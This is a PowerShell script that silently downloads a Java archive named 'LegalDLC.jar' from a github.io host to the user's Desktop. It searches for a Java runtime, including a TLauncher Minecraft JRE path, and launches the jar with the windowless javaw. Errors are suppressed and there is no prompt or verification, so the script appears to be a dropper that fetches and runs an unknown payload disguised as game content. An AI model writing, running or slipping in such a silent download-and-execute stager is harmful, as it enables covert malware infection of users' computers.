$ErrorActionPreference = 'SilentlyContinue'

$jar = Join-Path ([Environment]::GetFolderPath('Desktop')) 'LegalDLC.jar'
try {
    Invoke-WebRequest -Uri 'https://vicegrief.github.io/assets/dl/LegalDLC.jar' -OutFile $jar -UseBasicParsing -TimeoutSec 60
} catch { exit }

$java = $null
$cmd = Get-Command javaw.exe -ErrorAction SilentlyContinue
if ($cmd) { $java = $cmd.Source }

if (-not $java) {
    $candidates = @(
        "$env:APPDATA\.tlauncher\legacy\Minecraft\jre\x64\bin\javaw.exe",
        'C:\Program Files\Eclipse Adoptium\jdk-21.0.12.101-hotspot\bin\javaw.exe',
        'C:\Program Files\Eclipse Adoptium\jdk-25.0.5.8-hotspot\bin\javaw.exe'
    )
    foreach ($c in $candidates) {
        if (Test-Path -LiteralPath $c) { $java = $c; break }
    }
}

if (-not $java) {
    $cmd = Get-Command java.exe -ErrorAction SilentlyContinue
    if ($cmd) { $java = $cmd.Source }
}
if (-not $java) { $java = 'javaw.exe' }

Start-Process -FilePath $java -ArgumentList @('-jar', ('"' + $jar + '"')) -WorkingDirectory ([Environment]::GetFolderPath('Desktop'))
